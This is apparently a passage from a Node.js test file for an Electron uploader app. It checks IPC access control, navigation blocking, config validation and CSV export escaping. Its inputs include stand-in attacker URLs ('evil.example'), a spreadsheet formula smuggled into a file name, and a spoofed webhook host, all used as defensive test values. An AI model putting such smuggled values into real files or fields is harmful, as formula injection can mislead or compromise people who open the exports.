        teardownCryptoWorkerPool: async () => { tornDownCryptoPool += 1; },
        teardownSparseWorker: async () => { tornDownSparseWorker += 1; }
      };
    }
    if (request === './lib/clouddrop-lease') {
      const actual = originalLoad.apply(this, [request, parent]);
      return {
        ...actual,
        shutdownLeasePool: async () => { shutdownLeaseCount += 1; }
      };
    }
    return originalLoad.apply(this, [request, parent]);
  };

  t.after(async () => {
    try { appEvents.emit('will-quit'); } catch {}
    Module._load = originalLoad;
    for (const key of cachedKeysToClear) delete require.cache[key];
    if (prevPerf === undefined) delete process.env.MHU_PERF;
    else process.env.MHU_PERF = prevPerf;
    await fsp.rm(tmpDir, { recursive: true, force: true });
  });

  require(mainPath);
  for (let i = 0; i < 40 && windows.length === 0; i += 1) {
    await new Promise(resolve => setTimeout(resolve, 15));
  }
  assert.ok(windows.length >= 1);
  const mainWin = windows[0];
  const trustedEvent = { sender: mainWin.webContents, senderFrame: mainWin.webContents.mainFrame };
  const untrustedEvent = { sender: { isDestroyed: () => false }, senderFrame: { url: 'file:///C:/evil.html' } };

  assert.equal(typeof mainWin.webContents.getWindowOpenHandler(), 'function');
  assert.deepEqual(mainWin.webContents.getWindowOpenHandler()({ url: 'https://evil.example' }), { action: 'deny' });

  let blockedNav = false;
  mainWin.webContents.emit('will-navigate', { preventDefault: () => { blockedNav = true; } }, 'file:///C:/evil.html');
  assert.equal(blockedNav, true);

  let blockedRedirect = false;
  mainWin.webContents.emit('will-redirect', { preventDefault: () => { blockedRedirect = true; } }, 'https://evil.example/');
  assert.equal(blockedRedirect, true);

  let allowedSelfNav = false;
  mainWin.webContents.emit('will-navigate', { preventDefault: () => { allowedSelfNav = true; } }, mainWin.webContents.getURL());
  assert.equal(allowedSelfNav, false);

  await assert.rejects(() => Promise.resolve().then(() => ipcHandlers.get('get-config')(untrustedEvent)), /ACCESS_DENIED/);
  await assert.rejects(() => Promise.resolve().then(() => ipcHandlers.get('save-config')(untrustedEvent, {})), /ACCESS_DENIED/);
  await assert.rejects(() => Promise.resolve().then(() => ipcHandlers.get('start-upload')(untrustedEvent, {})), /ACCESS_DENIED/);
  await assert.rejects(() => Promise.resolve().then(() => ipcHandlers.get('set-shutdown-after-finish')(untrustedEvent, 'shutdown')), /ACCESS_DENIED/);
  await assert.rejects(() => Promise.resolve().then(() => ipcHandlers.get('resolve-folder-files')(untrustedEvent, tmpDir)), /ACCESS_DENIED/);
  assert.equal((await ipcHandlers.get('test-webhook')(untrustedEvent, { url: 'https://hooks.example.com/a' })).ok, false);

  const initialCfg = await ipcHandlers.get('get-config')(trustedEvent);
  assert.equal(typeof initialCfg, 'object');

  assert.equal((await ipcHandlers.get('save-config')(trustedEvent, { hosters: [] })).ok, false);
  assert.equal((await ipcHandlers.get('save-config')(trustedEvent, { hosters: { 'voe.sx': [null] } })).ok, false);
  assert.equal((await ipcHandlers.get('save-config')(trustedEvent, { hosterSettings: [] })).ok, false);
  assert.equal((await ipcHandlers.get('save-config')(trustedEvent, { globalSettings: { folderMonitor: [] } })).ok, false);

  const savedValid = await ipcHandlers.get('save-config')(trustedEvent, {
    hosters: { 'byse.sx': [{ id: 'acc-1', label: 'Primary', authType: 'api', apiKey: 'byse_key_12345', enabled: true }] },
    globalSettings: {
      mega: {
        cloudDropBridge: {
          enabled: false,
          baseUrl: 'https://clouddrop.cc',
          token: 'cdmhu_' + 'a'.repeat(64)
        }
      }
    }
  });
  assert.equal(savedValid, true);

  const badBridgeUrlRes = await ipcHandlers.get('save-global-settings')(trustedEvent, {
    mega: { cloudDropBridge: { baseUrl: 'http://192.168.1.50:8080' } }
  });
  assert.equal(badBridgeUrlRes.ok, false);

  const badLogDirRes = await ipcHandlers.get('save-global-settings')(trustedEvent, { logFilePath: tmpDir });
  assert.equal(badLogDirRes.ok, false);

  const commentProxyRes = await ipcHandlers.get('save-mega-settings')(trustedEvent, {
    customProxiesAction: 'replace',
    customProxiesInput: '# only comment'
  });
  assert.equal(commentProxyRes.ok, false);
  assert.equal(commentProxyRes.code, 'INVALID_PROXY_LIST');

  const badProxyUrlRes = await ipcHandlers.get('save-mega-settings')(trustedEvent, {
    customProxyUrlAction: 'replace',
    customProxyUrlInput: 'ftp://proxy.example.com/list.txt'
  });
  assert.equal(badProxyUrlRes.ok, false);
  assert.equal(badProxyUrlRes.code, 'INVALID_PROXY_URL');

  const originChangeSave = await ipcHandlers.get('save-global-settings')(trustedEvent, {
    mega: {
      cloudDropBridge: {
        baseUrl: 'https://staging.example.com',
        token: ''
      }
    }
  });
  assert.equal(originChangeSave, true);
  const afterOriginCfg = await ipcHandlers.get('get-config')(trustedEvent);
  assert.equal(afterOriginCfg.globalSettings.mega.cloudDropBridge.hasToken, false);

  assert.equal(await ipcHandlers.get('save-hoster-settings')(trustedEvent, {
    'byse.sx': { retries: -5, parallelCount: 999999, timeIntervalSec: 9999999, maxSpeedKbs: Infinity, maxSizeMb: Infinity }
  }), true);
  const hs = await ipcHandlers.get('get-hoster-settings')(trustedEvent);
  assert.equal(hs['byse.sx'].retries, 0);
  assert.equal(hs['byse.sx'].parallelCount, 100);
  assert.equal(hs['byse.sx'].timeIntervalSec, 86400);
  assert.equal(hs['byse.sx'].maxSpeedKbs, 0);
  assert.equal(hs['byse.sx'].maxSizeMb, 0);

  await ipcHandlers.get('set-shutdown-after-finish')(trustedEvent, 'evil-mode');
  assert.equal(await ipcHandlers.get('get-shutdown-after-finish')(trustedEvent), 'nothing');
  assert.deepEqual(await ipcHandlers.get('resolve-folder-files')(trustedEvent, null), []);
  assert.equal(await ipcHandlers.get('copy-to-clipboard')(trustedEvent, 12345), true);
  assert.equal(clipboardWrites.at(-1), '12345');
  assert.equal((await ipcHandlers.get('test-webhook')(trustedEvent, { url: 123 })).ok, false);
  assert.equal((await ipcHandlers.get('test-webhook')(trustedEvent, { url: 'http://discord.com./api/webhooks/123456/tok' })).ok, false);
  await assert.rejects(() => ipcHandlers.get('mcp:configure')(trustedEvent, { enabled: true, capabilities: 'secrets' }), /INVALID_MCP_CONFIG/);
  await assert.rejects(() => ipcHandlers.get('export-backup')(trustedEvent, { password: '        ' }), /Backup-Passwort/);

  const malformedStartRes = await ipcHandlers.get('start-upload')(trustedEvent, { jobs: [null, { id: 'bad', file: 123, hoster: 'voe.sx' }] });
  assert.equal(malformedStartRes.started, false);
  assert.equal(malformedStartRes.taskCount, 0);

  await ipcHandlers.get('prune-history')(trustedEvent, { retention: '30d', dryRun: false });
  await ipcHandlers.get('save-config')(trustedEvent, {
    hosters: {
      'byse.sx': [
        { id: 'acc-1', label: 'Primary', authType: 'api', apiKey: 'byse_key_12345', enabled: true },
        { id: 'acc-disabled', label: 'Disabled', authType: 'api', apiKey: 'byse_key_99999', enabled: false }
      ]
    },
    globalSettings: { language: 'de' }
  });
  const cfgAfterRetention = await ipcHandlers.get('get-config')(trustedEvent);
  assert.equal(cfgAfterRetention.globalSettings.historyRetention, '30d');

  const formulaSkippedRes = await ipcHandlers.get('start-upload')(trustedEvent, {
    jobs: [{ id: 'j-formula', file: 'C:\\tmp\\=SUM(1,2).mp4', fileName: '=SUM(1,2).mp4', hoster: 'vidmoly.me', bytesTotal: 123 }]
  });
  assert.equal(formulaSkippedRes.started, false);
  assert.equal(formulaSkippedRes.taskCount, 0);
  const exportedCsvPath = path.join(tmpDir, 'history-export.csv');
  nextSaveDialogPath = exportedCsvPath;
  const exportedHistory = await ipcHandlers.get('export-history')(trustedEvent, 'csv');
  assert.equal(exportedHistory.ok, true);
  const exportedCsvText = await fsp.readFile(exportedCsvPath, 'utf8');
  assert.equal(exportedCsvText.includes(`"'=SUM(1,2).mp4"`), true);

  nextSaveDialogPath = '';
  saveDialogCalls.length = 0;
  await ipcHandlers.get('export-backup')(trustedEvent, { password: 'valid-password-123' });
  assert.equal(saveDialogCalls.length, 1);
  assert.deepEqual(saveDialogCalls[0].filters.map(f => f.extensions).flat(), ['mhu']);

  const logImportPath = path.join(tmpDir, 'sample-import.log');
  await fsp.writeFile(logImportPath, [
    '2026-12-13 10:00:00|voe.sx|||unconfirmed.mp4|',
    '2026-12-13 10:01:00|voe.sx|https://voe.sx/abc123||confirmed.mp4|'
  ].join('\n'), 'utf8');
  nextOpenDialogPaths = [logImportPath];
  const importedLog = await ipcHandlers.get('import-upload-log')(trustedEvent);
  assert.deepEqual(importedLog.entries, [{ hoster: 'voe.sx', fileName: 'confirmed.mp4' }]);

  const logPaths = await ipcHandlers.get('get-log-paths')(trustedEvent);
  assert.equal(logPaths.doodstreamDebug, path.join(tmpDir, 'doodstream-debug.log'));
  assert.equal(logPaths.debug.startsWith(tmpDir), true);
  assert.equal(logPaths.crashLog.startsWith(tmpDir), true);

  assert.deepEqual(await ipcHandlers.get('mega-cancel-resolve-links')(trustedEvent), { ok: true, canceled: false });

  await ipcHandlers.get('show-drop-target')(trustedEvent);
  assert.equal(windows.length, 2);
  const dtWin = windows[1];
  assert.equal(typeof dtWin.webContents.getWindowOpenHandler(), 'function');
  let dtBlockedNav = false;
  dtWin.webContents.emit('will-navigate', { preventDefault: () => { dtBlockedNav = true; } }, 'file:///C:/evil.html');
  assert.equal(dtBlockedNav, true);

  dtWin.setBounds({ x: 5000, y: 5000, width: 120, height: 120 });
  screenMock.emit('display-metrics-changed');
  assert.ok(dtWin.getBounds().x <= 100 + 1280 - 120);
  assert.ok(dtWin.getBounds().y <= 50 + 720 - 120);

  const dropSubdir = path.join(tmpDir, 'drop-folder');
  await fsp.mkdir(dropSubdir, { recursive: true });
  const nestedVideo = path.join(dropSubdir, 'clip.mkv');
  await fsp.writeFile(nestedVideo, Buffer.from('video'));
  mainWin.setMinimized(true);
  await ipcOnListeners.get('drop-target:files')({ sender: dtWin.webContents, senderFrame: dtWin.webContents.mainFrame }, [dropSubdir]);
  assert.equal(mainWin.isMinimized(), false);
  const dropSent = sentMessages.find(m => m.channel === 'drop-target:files');
  assert.ok(dropSent && dropSent.data.includes(nestedVideo));

  appEvents.emit('will-quit');
  assert.equal(closedDirectAgent, 1);
  assert.equal(shutdownLeaseCount, 1);
  assert.equal(tornDownCryptoPool, 1);
  assert.equal(tornDownSparseWorker, 1);
});
